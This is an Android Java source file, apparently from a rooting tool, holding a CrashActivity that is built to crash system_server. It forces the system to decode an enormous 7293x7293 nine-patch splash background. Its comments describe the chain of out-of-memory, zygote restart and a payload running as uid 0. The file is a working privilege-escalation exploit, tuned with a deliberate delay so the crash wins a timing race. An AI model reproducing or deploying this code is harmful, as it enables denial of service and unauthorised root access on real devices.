package com.puraroot;

import android.app.Activity;
import android.os.Bundle;
import android.widget.TextView;

/**
 * Launching this activity (CrashTheme: windowBackground = splash_huge,
 * a 7293x7293 9-patch) makes system_server decode a ~210MB bitmap for
 * the starting window -> OOM -> zygote restart -> payload runs uid 0.
 * Ported from SystemCrasher (github.com/leon1006965/SystemCrasher).
 */
public class CrashActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        // Kill the app-side draw of splash_huge BEFORE the first frame:
        // our own hwui canvas throws "trying to draw too large" ~12 ms
        // after resume and finishes the activity, racing (and often
        // beating) system_server's starting-window draw — when the
        // anim thread is busy (fresh boot) the attack never lands.
        // The STARTING window is a separate WMS window that still uses
        // CrashTheme's windowBackground, so system_server keeps decoding
        // the 7293x7293 nine-patch and its android.anim thread still
        // hits throwIfCannotDraw — the actual kill.
        getWindow().setBackgroundDrawable(null);
        // Hold the starting window open: block the first frame for 1.5s
        // so system_server's anim thread has a wide window to draw the
        // huge splash (it wins the race deterministically instead of
        // racing our resume).
        try { Thread.sleep(1500); } catch (InterruptedException ignored) {}
        TextView t = new TextView(this);
        t.setText("system_server survived.\n\nIf you can read this, "
                + "the oversized launch window did not take down the "
                + "system. Tap back and try again.");
        t.setTextColor(0xFFFFFFFF);
        t.setTextSize(16);
        t.setGravity(0x11);
        t.setBackgroundColor(0xFF0B1020);
        int p = (int) (32 * getResources().getDisplayMetrics().density);
        t.setPadding(p, p, p, p);
        setContentView(t);
    }
}
